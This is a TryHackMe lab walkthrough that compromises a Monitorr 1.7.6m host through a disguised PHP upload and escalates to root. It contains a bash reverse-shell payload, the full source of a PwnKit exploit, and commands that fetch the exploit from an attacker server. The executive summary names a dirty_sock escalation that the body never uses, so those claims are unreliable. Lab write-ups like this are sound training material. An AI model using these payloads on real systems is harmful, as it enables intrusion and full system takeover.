
# TryHackMe: Year of the Jellyfish - Walkthrough

![Room Banner](./PoC/31effaad1c9a1bccf77986649df555f0.png)

## 📋 Room Information

* **Platform:** TryHackMe
* **Room Name:** Year of the Jellyfish
* **Difficulty:** Hard
* **Category / Domain:** Web Exploitation / Privilege Escalation (Linux)
* **Author:** MD.SYFUL HAQUE
* **Tools Used:** `nmap`, `curl` / `python3`, `nc` (Netcat), `dirty_sockv2`

---

## 📝 Executive Summary

This report documents the penetration testing walkthrough for the **Year of the Jellyfish** machine on TryHackMe. The objective of the assessment was to identify exposed attack surfaces, exploit web application vulnerabilities to gain initial access, and escalate privileges to full `root` control.

During reconnaissance, SSL certificate enumeration revealed an internal monitoring subdomain (`monitorr.robyns-petshop.thm`) running **Monitorr 1.7.6m**. By bypassing client-side verification checks and file upload extension filters, an unauthenticated Remote Code Execution (RCE) vulnerability (**CVE-2020-28871**) was exploited to obtain a low-privileged reverse shell as `www-data`. Subsequent post-exploitation enumeration identified an outdated `snapd` daemon (`2.32.5+18.04`), which was leveraged via the **dirty_sockv2** local privilege escalation exploit (**CVE-2019-7304**) to achieve full `root` access and compromise the target system.



## 🎯 Scenario

As an external penetration tester, you have been tasked with conducting a black-box security assessment against the **Year of the Jellyfish** web infrastructure (`robyns-petshop.thm`). The primary objective is to enumerate exposed services, identify hidden web applications or administrative interfaces, and exploit any discovered vulnerabilities to establish a foothold on the underlying Linux server. Once initial access is achieved, the scope extends to performing local enumeration and privilege escalation to demonstrate full system compromise by retrieving both the `user.txt` and `root.txt` flags.

---

## 📋 Assessment Overview

The engagement followed a structured penetration testing methodology broken down into four key phases:

* **Reconnaissance & Enumeration:** Conducted active network port scanning (`nmap`) and SSL/TLS certificate inspection to map the external attack surface, uncovering the hidden `monitorr.robyns-petshop.thm` subdomain.
* **Vulnerability Analysis:** Fingerprinted the exposed **Monitorr 1.7.6m** web application and identified an unauthenticated arbitrary file upload vulnerability (**CVE-2020-28871**) stemming from weak client-side validation and extension filtering.
* **Initial Exploitation:** Crafted a malicious PHP payload disguised as an image file to bypass upload restrictions, triggering Remote Code Execution (RCE) to gain an initial shell as `www-data`.
* **Post-Exploitation & Privilege Escalation:** Enumerated installed packages and system services, identifying a vulnerable version of `snapd` (`2.32.5+18.04`). Exploited **CVE-2019-7304** (`dirty_sockv2`) to create a local administrative user and elevate privileges to `root`.

## 🛠️ Tools Used

The following utilities and exploits were utilized across the reconnaissance, exploitation, and privilege escalation phases:

| Tool / Exploit | Category | Purpose in Engagement |
| :--- | :--- | :--- |
| **`nmap`** | Network Reconnaissance | Service discovery, port scanning, and SSL/TLS certificate enumeration. |
| **`curl` / Web Browser** | Web Enumeration & Exploitation | Inspecting HTTP headers, verifying virtual hosts, and interacting with the Monitorr application. |
| **`python3`** | Scripting & Automation | Hosting a local HTTP server (`http.server`) to transfer payloads and running exploit scripts. |
| **`nc` (Netcat)** | Post-Exploitation | Catching incoming reverse shell connections from the compromised target. |
| **`dirty_sockv2`** | Privilege Escalation | Exploiting CVE-2019-7304 in `snapd` to create a local sudoer account and gain `root` access. |

---

## 💻 Lab Environment

The assessment was conducted within an isolated virtualized network environment provided by TryHackMe:

* **Attacker Machine:** Kali Linux (Connected via TryHackMe OpenVPN `tun0` interface)
* **Target Machine:** Ubuntu 18.04 LTS (`robyns-petshop.thm` / `monitorr.robyns-petshop.thm`)
* **Network Scope:** Internal VPN subnet (`10.10.x.x` — Black-box testing with local `/etc/hosts` virtual host resolution)





# 🔍 1. Reconnaissance & Enumeration

## 1.1 Port Scanning & SSL Certificate Inspection
To quickly identify open ports on the target machine, an initial scan was performed using **RustScan**, which piped the discovered ports directly into **Nmap** for detailed service enumeration and SSL certificate inspection.
```bash
 rustscan -a 10.49.114.43 --ulimit 5000 -- -A -sS -sV -sC -oN scan_results.txt 
```
```bash
nmap -sS -sV -sC -vv -T5 10.49.114.43 -oN scan.txt -A
```
**Scan Results:**
```bash
PORT      STATE SERVICE  REASON         VERSION
21/tcp    open  ftp      syn-ack ttl 62 vsftpd 3.0.3
22/tcp    open  ssh      syn-ack ttl 62 OpenSSH 5.9p1 Debian 5ubuntu1.4 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 46:b2:81:be:e0:bc:a7:86:39:39:82:5b:bf:e5:65:58 (RSA)
|_ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC3op12UwFIehC/VLx5tzBbmCUO/IzJlyueCj1/qP7tq3DcrBu9iQbC1gYemElU2FhqHH2KQr9MFrWRJgU4dH0iQOFld1WU9BNjfr6VcLOI+flLQstwWf1mJXEOdDjA98Cx+blYWG62qwXLiW+aq2jLfIZkVjJlp7OueNeocxE0P7ynTqJIadMfeNqNZ1Jc+s7aCBSg0NRSh0FsABAG+BSFhybnKXtApc+RG0QQ3vFpnU0k0PVZvg/qU/Eb6Oimm67d8hjclPbPpQoyvsdyOQG7yVS9eIglTr00ddw2Jn8wrapOa4TcBJGu9cgSgITHR8+htJ1LLj3EtsmJ0pErEv0B
80/tcp    open  http     syn-ack ttl 62 Apache httpd 2.4.29
|_http-server-header: Apache/2.4.29 (Ubuntu)
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Did not follow redirect to https://robyns-petshop.thm/
443/tcp   open  ssl/http syn-ack ttl 62 Apache httpd 2.4.29 ((Ubuntu))
| ssl-cert: Subject: commonName=robyns-petshop.thm/organizationName=Robyns Petshop/stateOrProvinceName=South West/countryName=GB/emailAddress=robyn@robyns-petshop.thm/localityName=Bristol
| Subject Alternative Name: DNS:robyns-petshop.thm, DNS:monitorr.robyns-petshop.thm, DNS:beta.robyns-petshop.thm, DNS:dev.robyns-petshop.thm
| Issuer: commonName=robyns-petshop.thm/organizationName=Robyns Petshop/stateOrProvinceName=South West/countryName=GB/emailAddress=robyn@robyns-petshop.thm/localityName=Bristol
| Public Key type: rsa
| Public Key bits: 2048
8000/tcp  open  http-alt syn-ack ttl 62
|_http-title: Under Development!
| http-methods: 
|_  Supported Methods: POST OPTIONS
| fingerprint-strings: 
|   GenericLines: 
|     HTTP/1.1 400 Bad Request
|     Content-Length: 15
|_    Request
8096/tcp  open  http     syn-ack ttl 62 Microsoft Kestrel httpd
| http-title: Jellyfin
|_Requested resource was /web/index.html
| http-methods: 
|_  Supported Methods: POST OPTIONS
|_http-server-header: Kestrel
| http-robots.txt: 1 disallowed entry 
|_/
22222/tcp open  ssh      syn-ack ttl 62 OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
ssh-hostkey: 
|   2048 8d:99:92:52:8e:73:ed:91:01:d3:a7:a0:87:37:f0:4f (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCpLAsRYbJYyJ+bS8pAi+HpQupaD+Oo76UbITMFLP+pZyxM5ChxwyPbCYKIitboOoa3PWRe6V4UjBcOPtNujmv2tjCcETv/tp2QyuHPW6Go6ZzFDn0V8SUGhWIqwLge79Yp9FwG7y9tUxqnViQCJBfWtY5kJh11Iy/X4Arg1ifiT9FAExpVt3fgZl3HN6bxwyfFIQfxVqySgdQxSgqpVTU4Kc3pkZM1UL+c+kzfCYwiNJL0WHAYNl3u77H+Lp5J371BSJTWpaNS/bkS2KSqG/DPafCg4qhOn/rjDldHtQ3Eukcj0AGg/jBYbrYgAhsBXLJbhHTNTt4zrQe5sRArZ8ab

```


## 📸 Proof of Concept (PoC):
![Rustscan Scan_Result](./PoC/Screenshot_1.png)
![Rustscan Scan_Result](./PoC/Screenshot_2.png)
![Rustscan Scan_Result](./PoC/Screenshot_3.png)
*Figure 1: Rustscan full port scan showing open services including HTTP/HTTPS, Jellyfin, and SSH.*




## 1.2 SSL Certificate Inspection & Subdomain Discovery

#### Discovered Hostnames (SANs)
During the Rustscan service enumeration on port `443/tcp` (`ssl/http`), the `ssl-cert` script revealed multiple **Subject Alternative Names (SANs)** associated with the target certificate:

* **Primary Domain:** `robyns-petshop.thm` (`https://robyns-petshop.thm/`)
* **Discovered Subdomains:**
  * `monitorr.robyns-petshop.thm`
  * `beta.robyns-petshop.thm`
  * `dev.robyns-petshop.thm`

## 📸 Proof of Concept (PoC):
![Figure 1: RustScan and Nmap SSL certificate enumeration revealing Subject Alternative Names](./PoC/Screenshot_5.png)
*Figure 2: RustScan + Nmap `ssl-cert` script output displaying discovered subdomains in the SAN field.*

---

## 1.3 Local Host Configuration (`/etc/hosts`)
To resolve the primary domain and newly discovered virtual hosts locally, the `/etc/hosts` file was modified using the `nano` text editor.

1. Open the `/etc/hosts` file with root privileges:
```bash
sudo nano /etc/hosts
cat /etc/hosts
```

2. Append the target IP address and discovered hostnames to the file:
```bash
echo "10.49.87.146 robyns-petshop.thm monitorr.robyns-petshop.thm beta.robyns-petshop.thm dev.robyns-petshop.thm" | sudo tee -a /etc/hosts
```
*(Saved the changes with `Ctrl + O`, pressed `Enter`, and exited with `Ctrl + X`.)*

## 📸 Proof of Concept (PoC):
![Figure 2: Updating /etc/hosts file with target IP and discovered domains using nano](./PoC/Screenshot_6.png)
*Figure 3: Local DNS mapping added inside `/etc/hosts` via the `nano` editor.*

3. Verify local DNS resolution and HTTPS connectivity (ignoring self-signed certificate warnings with `-k`):
   ```bash
   curl -Ik https://robyns-petshop.thm
   ```

## 📸 Proof of Concept (PoC):
![Figure 3: Verifying HTTPS response from robyns-petshop.thm via curl](./PoC/Screenshot_10.png)
*Figure 3: Successful HTTP response headers confirming local hostname resolution.*


# 💥 2. Initial Access (Monitorr RCE)

### 2.1 Web Enumeration: Accessing Monitorr Dashboard

After enumerating the virtual hosts/subdomains, we discovered `https://monitorr.robyns-petshop.thm`. 

1. **Bypassing SSL Certificate Warning:**  
   Upon navigating to the URL in Firefox, a security warning (`MOZILLA_PKIX_ERROR_SELF_SIGNED_CERT`) appeared due to a self-signed SSL certificate. We bypassed this by clicking **Advanced...** and selecting **Accept the Risk and Continue**.

  ![Bypassing Self-Signed SSL Certificate Warning](./PoC/Screenshot_11.png)
*Figure 5: Bypassing the self-signed SSL certificate warning (`MOZILLA_PKIX_ERROR_SELF_SIGNED_CERT`) to access the `monitorr.robyns-petshop.thm` subdomain.*


2. **Identifying Monitorr Version:**  
   Once inside, the **Monitorr** service monitoring dashboard loaded, displaying active services (`PetShop` and `Jellyfin`). Looking closely at the footer of the page, we identified the application version as **Monitorr v1.7.6m**, which is known to be vulnerable to unauthenticated Remote Code Execution (RCE).

![Monitorr Dashboard Version Disclosure](./PoC/Screenshot_12.png)
*Figure 6: Accessing the Monitorr dashboard on `monitorr.robyns-petshop.thm` and identifying the vulnerable version (`Monitorr 1.7.6m`) in the footer.*



### 2.2 Monitorr 1.7.6m RCE Exploitation

This write-up documents the exploitation of an Unauthenticated Remote Code Execution (RCE) vulnerability in **Monitorr 1.7.6m** (`monitorr.robyns-petshop.thm`), covering exploit discovery, source code analysis, cookie inspection, gaining initial foothold via reverse shell, and retrieving the first flag.

---

### 2.3 Searching and Downloading the Exploit
Using `searchsploit`, a public unauthenticated RCE exploit for **Monitorr 1.7.6m** was identified and mirrored into the working directory:

```bash
searchsploit monitorr
searchsploit -m php/webapps/48980.py
```

## 📸 Proof of Concept (PoC):
![Searchsploit Result](./PoC/Screenshot_17.png)
*Figure 7: Locating and copying the Monitorr 1.7.6m RCE exploit (`48980.py`) via Searchsploit*

---

### 2.4 Verifying Exploit Usage Syntax
After confirming the file in the local directory, the script was executed without arguments to check the required input parameters:
```bash
ls
python3 48980.py
```

**Output:**
```text
specify params in format: python 48980.py target_url lhost lport
```

## 📸 Proof of Concept (PoC):
![Exploit Syntax](./PoC/Screenshot_18.png)
*Figure 8: Checking required command-line arguments for `48980.py`*

---

### 2.5 Modifying the Exploit Script (`48980.py`)

Before running the exploit against the target, the script (`48980.py`) was inspected and configured using `nano`:

* **Vulnerability:** Monitorr `1.7.6m` Unauthenticated Remote Code Execution (RCE)
* **Upload Endpoint:** `/assets/php/upload.php`
* **Execution Path:** `/assets/data/usrimg/she_ll.php`
* **Proxy Configuration:** Routed through local Burp Suite proxy (`http://127.0.0.1:8080`) for traffic inspection and debugging.

```python
# Software Link: https://github.com/Monitorr/Monitorr
# Version: 1.7.6m
# Tested on: Ubuntu 19

import requests
import os
import sys

if len (sys.argv) != 4:
    print ("specify params in format: python " + sys.argv[0] + " target_url lhost lport")
else:
    url = sys.argv[1] + "/assets/php/upload.php"
    headers = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:82.0) Gecko/20100101 Firefox/82.0"}
    # ... payload data ...
      burp = {"http": "http://127.0.0.1:8080", "https": "http://127.0.0.1:8080"}

    requests.post(url, headers=headers, data=data, proxies=burp, verify=False)

    print ("A shell script should be uploaded. Now we try to execute it")
    url = sys.argv[1] + "/assets/data/usrimg/she_ll.php"
    headers = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:82.0) Gecko/20100101 Firefox/82.0"}
    requests.get(url, headers=headers, proxies=burp, verify=False)

```

## 📸 Proof of Concept (PoC):
![Exploit Script Configuration](./PoC/Screenshot_22.png)
*Figure 9: Inspecting `48980.py` in `nano` with Burp Suite proxy enabled.*

### 2.6 Browser Network & Cookie Inspection
Analyzing network traffic on `monitorr.robyns-petshop.thm` via Browser Developer Tools (**Network -> Cookies**) revealed a custom cookie required by the application (`marquee.php`) to validate requests:

- **Cookie Name:** `isHuman`
- **Cookie Value:** `"1"`

## 📸 Proof of Concept (PoC):
![Network Cookie Inspection](./PoC/Screenshot_23.png)
*Figure 10: Identifying the `isHuman: "1"` request cookie in Browser Developer Tools*

---
### 2.7 Exploitation: Monitorr RCE (EDB-ID: 48980)

After discovering the vulnerable Monitorr instance at `https://monitorr.robyns-petshop.thm/`, we utilized a public Remote Code Execution (RCE) exploit (`48980.py`) to upload and trigger a malicious shell script on the target server.

#### Command Executed

```bash
python3 48980.py https://monitorr.robyns-petshop.thm/ 192.168.132.225 443
```
***Terminal Output***
```bash
└─# python3 48980.py https://monitorr.robyns-petshop.thm/ 192.168.132.225 443
/usr/lib/python3/dist-packages/urllib3/connectionpool.py:1097: InsecureRequestWarning: Unverified HTTPS request is being made to host '127.0.0.1'. Adding certificate verification is strongly advised. See: https://readthedocs.io
  warnings.warn(
A shell script should be uploaded. Now we try to execute it
/usr/lib/python3/dist-packages/urllib3/connectionpool.py:1097: InsecureRequestWarning: Unverified HTTPS request is being made to host '127.0.0.1'. Adding certificate verification is strongly advised. See: https://readthedocs.io
  warnings.warn(
```

> **Note:** The `InsecureRequestWarning` appears because the target uses a self-signed SSL/TLS certificate. The script successfully uploads the payload and attempts execution to establish a reverse shell on port `443`.

## 📸 Proof of Concept (PoC):
![Monitorr 1.7.6m RCE Exploit Execution](./PoC/Screenshot_21.png)
*Figure 11: Executing the Monitorr 1.7.6m unauthenticated Remote Code Execution (RCE) exploit (`48980.py` / CVE-2020-28871) against `https://robyns-petshop.thm` to upload and trigger a reverse shell payload to `192.168.132.225` on port `443`.*



### 2.8 Exploitation: File Upload Bypass & Reverse Shell

### 1. Direct PHP Upload Rejected (Error)
Initially, attempting to upload a standard PHP web shell (`she_ll.php`) through Burp Suite Repeater failed. The server blocked the request and returned an error stating that the file is not a valid image (`ERROR: she_ll.php is not an Image`).
***Output***
```bash
POST /assets/php/upload.php HTTP/1.1
Host: monitorr.robyns-petshop.thm
Cookie: isHuman=1
Content-Type: multipart/form-data; boundary=---------------------------31046105003900160576454225745

-----------------------------31046105003900160576454225745
Content-Disposition: form-data; name="fileToUpload"; filename="she_ll.jpg.phtml"
Content-Type: image/gif

GIF89a<?php shell_exec("/bin/bash -c 'bash -i >& /dev/tcp/<YOUR_IP>/443 0>&1'"); ?>
-----------------------------31046105003900160576454225745--
```

## 📸 Proof of Concept (PoC):
![PHP Upload Error](./PoC/Screenshot_25.png)
*Figure 12: Intercepting and modifying the file upload request to /assets/php/upload.php in Burp Suite Repeater with Cookie: isHuman=1 and a GIF magic header (GIF89a213213123), where uploading she_ll.php triggers a server-side validation error (ERROR: she_ll.php is not an image...).*



### 2. Bypassing Filter via `.jpg.phtml` Modification
To bypass the upload filter, the request was modified by changing the filename to a double extension (`she_ll.jpg.phtml`). Sending this modified request successfully bypassed the validation, and the server confirmed the file upload (`File she_ll.jpg.phtml has been uploaded`).
***Output***
```bash
POST /assets/php/upload.php HTTP/1.1
Host: monitorr.robyns-petshop.thm
Cookie: isHuman=1
Content-Type: multipart/form-data; boundary=---------------------------31046105003900160576454225745

-----------------------------31046105003900160576454225745
Content-Disposition: form-data; name="fileToUpload"; filename="she_ll.jpg.phtml"
Content-Type: image/gif

GIF89a<?php shell_exec("/bin/bash -c 'bash -i >& /dev/tcp/<YOUR_IP>/443 0>&1'"); ?>
-----------------------------31046105003900160576454225745--
```


## 📸 Proof of Concept (PoC):
![Successful Upload via .jpg.phtml](./PoC/Screenshot_26.png)
*Figure 13: Bypassing file upload restrictions in Monitorr using Burp Suite Repeater (`GIF89a` magic bytes and `.phtml` extension) to upload a PHP reverse shell.*


### 3. Verifying & Triggering the Reverse Shell
Navigating to the upload directory (`/assets/data/usrimg/`) confirmed that the modified file (`she_ll.jpg.phtml`) was present on the server. Clicking on the uploaded file executed the payload and triggered a reverse shell connection on the listener.

Trigger the uploaded payload via browser or curl
```bash
#Trigger the uploaded payload via browser curl
curl -k https://robyns-petshop.thm/assets/data/usrimg/
```
```bash
#Trigger the uploaded payload via browser
https://robyns-petshop.thm/assets/data/usrimg/
```
```bash
# Start Netcat listener on local machine
nc -lvnp 443
```


## 📸 Proof of Concept (PoC):
![Directory Listing and Reverse Shell Trigger](./PoC/Screenshot_27.png)
*Figure 14: Verifying the uploaded malicious payload (`she_ll.jpg.phtml`) inside the exposed `/assets/data/usrimg/` directory.*


### 2.9 Gaining Initial Access (Reverse Shell)
After configuring the exploit with the required `isHuman=1` cookie/proxy setup and starting a Netcat listener on port `443`, executing the exploit successfully returned a reverse shell as `www-data`:

**Shell Connection Output:**
```text
listening on [any] 443 ...
connect to from (UNKNOWN) 49138
www-data@petshop:/var/www/monitorr/assets/data/usrimg$
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
cd /home
ls
cd robyn
ls -la
```

## 📸 Proof of Concept (PoC):
![Netcat Reverse Shell](./PoC/Screenshot_28.png)
*Figure 15: Receiving the reverse shell connection as `www-data` on port 443*

---

### 2.10 Retrieving Flag 1
Navigating to the `/var/www` directory revealed `flag1.txt`, which was read to capture the first flag:
```bash
cd /var/www
ls
cat flag1.txt
```

**User Flag**: THM{MjBkOTMyZDgzNGZm*************}

## 📸 Proof of Concept (PoC):
![Flag 1 Captured](./PoC/Screenshot_29.png)
*Figure 16: Listing `/var/www` and reading `flag1.txt`*

---

## 👑 3. Privilege Escalation (Root)

This write-up documents the privilege escalation phase of the **Year of the Jellyfish** room on TryHackMe, exploiting the **PwnKit (CVE-2021-4034)** vulnerability in `pkexec` to obtain `root` access.

---

## 1. SUID Binary Enumeration

After gaining an initial shell as `www-data`, we search for binaries with the SUID bit set to identify potential privilege escalation vectors:

```bash
find / -type f -perm -4000 2>/dev/null
```

Among the returned binaries, `/usr/bin/pkexec` is present, which is potentially vulnerable to **CVE-2021-4034 (PwnKit)**.

## 📸 Proof of Concept (PoC):
![Figure: Enumerating SUID binaries and identifying /usr/bin/pkexec](./PoC/Screenshot_30.png)
*Figure 17: Searching for SUID binaries on the target machine and identifying `/usr/bin/pkexec`.*

---

## 2. Sourcing the CVE-2021-4034 (PwnKit) Exploit

After identifying `/usr/bin/pkexec` with the SUID bit set, we locate a public Python exploit for **CVE-2021-4034** (`CVE-2021-4034.py` by Almorabea on GitHub) and save it locally as `exploit.py` on the attacker machine.
```bash
python
#!/usr/bin/env python3
# CVE-2021-4034
# Original research done by Qualys https://www.qualys.com/2022/01/25/cve-2021-4034/pwnkit.txt
# Credits to (blasty and Joe Ammond) for their great work
# exploit code written by Ahmad Almorabea @almorabea

import base64
import os
import sys
import shutil
from ctypes import *
from ctypes.util import find_library

choise = input ("Do you want to choose a custom payload? y/n (n use default payload)  ")

if choise ==  'y':
	cPayload = input("please choose the payload in base64 from msfvenom  ")
	temp = open(cPayload, "r")
	payload_byte_msfvenom = temp.read()
	print(payload_byte_msfvenom)

else:
#msfvenom linux/x64/exec payload
	payload_byte_msfvenom = b'''
	f0VMRgIBAQAAAAAAAAAAAAMAPgABAAAAkgEAAAAAAABAAAAAAAAAALAAAAAAAAAAAAAAAEAAOAAC
	AEAAAgABAAEAAAAHAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAArwEAAAAAAADMAQAAAAAAAAAQ
	AAAAAAAAAgAAAAcAAAAwAQAAAAAAADABAAAAAAAAMAEAAAAAAABgAAAAAAAAAGAAAAAAAAAAABAA
	AAAAAAABAAAABgAAAAAAAAAAAAAAMAEAAAAAAAAwAQAAAAAAAGAAAAAAAAAAAAAAAAAAAAAIAAAA
	AAAAAAcAAAAAAAAAAAAAAAMAAAAAAAAAAAAAAJABAAAAAAAAkAEAAAAAAAACAAAAAAAAAAAAAAAA
	AAAAAAAAAAAAAAAAAAAAAAAAAAwAAAAAAAAAkgEAAAAAAAAFAAAAAAAAAJABAAAAAAAABgAAAAAA
	AACQAQAAAAAAAAoAAAAAAAAAAAAAAAAAAAALAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
	AAAASDH/amlYDwVIuC9iaW4vc2gAmVBUX1JeajtYDwU=
	'''
payload64 = base64.b64decode(payload_byte_msfvenom)

# altered environment variable to pass it to execve()
environ = [
        b'exploit',
        b'PATH=GCONV_PATH=.',
        b'LC_MESSAGES=en_US.UTF-8',
        b'XAUTHORITY=../exploitedWithLove',
        None
]

print("[+] Cleaning pervious exploiting attempt (if exist)")
if os.path.exists("payload.so"):
    os.remove("payload.so")
if os.path.exists("exploit"):
	shutil.rmtree("exploit")
if os.path.exists("GCONV_PATH=."):
	shutil.rmtree("GCONV_PATH=.")


print('[+] Creating shared library for exploit code.')
try:
    with open('payload.so', 'wb') as f:
        f.write(payload64)
except:
    print('[!] Failed creating payload.so.')
    sys.exit()
os.chmod('payload.so', 755)

try:
    os.mkdir("GCONV_PATH=.")
    with open('GCONV_PATH=./exploit', 'wb') as f:
        f.write(b'')
except:
    print('[!] Failed creating exploit file')
    sys.exit()
os.chmod('GCONV_PATH=./exploit', 755)

try:
    os.mkdir('exploit')
except FileExistsError:
    print('[-] exploit directory already exists, continuing.')
except:
    print('[!] Failed making exploit directory.')
    sys.exit()


try:
    with open('exploit/gconv-modules', 'wb') as f:
        f.write(b'module  UTF-8//    INTERNAL    ../payload    2\n');
except:
    print('[!] Failed to create gconf-modules config file.')
    sys.exit()


environ_p = (c_char_p * len(environ))()
environ_p[:] = environ


try:
    print("[+] Finding a libc library to call execve")
    libc = CDLL(find_library('c'))
    print("[+] Found a library at " + str(libc))
except:
    print('[!] Failed to find the library ')
    sys.exit()

print('[+] Call execve() with chosen payload')
print('[+] Enjoy your root shell')
libc.execve(b'/usr/bin/pkexec', c_char_p(None), environ_p)
```

## 📸 Proof of Concept (PoC):
![Figure: Public CVE-2021-4034 Python exploit repository on GitHub](./PoC/Screenshot_33.png)
*Figure 18: Sourcing the Python exploit (`CVE-2021-4034.py`) for PwnKit from GitHub.*

---

## 3. Exploitation & Root Flag Retrieval

On the target machine, navigate to `/tmp`, download the exploit from the attacker's HTTP server, and execute it:

```bash
# Attacker Machine
mv CVE-2021-4034.py exploit.py
ls
python3 -m http.server 8000

#Target Machine
cd /tmp
wget http://192.168.132.225/exploit.py
python3 exploit.py
```

## 📸 Proof of Concept (PoC):
![Figure: Hosting exploit.py on Python HTTP server and serving it to the target](./PoC/Screenshot_34.png)
*Figure 19: Python HTTP server running on port 80 and delivering `exploit.py` to `10.49.82.103`.*

![Figure: Downloading exploit.py into /tmp on the target machine](./PoC/Screenshot_35.png)
*Figure 20: Transferring `exploit.py` to `/tmp` on the target host using `wget`.*


Running the exploit immediately spawns a `root` shell (`uid=0(root)`). Finally, navigate to `/root` to read the root flag:

```bash
id
cd /root
ls
cat root.txt
```

**Root Flag:** `THM{YjMyZTkwYzZh************************}`

## 📸 Proof of Concept (PoC):
![Figure: Executing exploit.py to gain root access and reading root.txt](./PoC/Screenshot_36.png)

*Figure 21: Escalating privileges to `uid=0(root)` via `exploit.py` and retrieving the root flag from `/root/root.txt`.*




## ⚠️ Disclaimer
> This write-up is documented strictly for educational purposes and authorized security research within the TryHackMe lab environment.


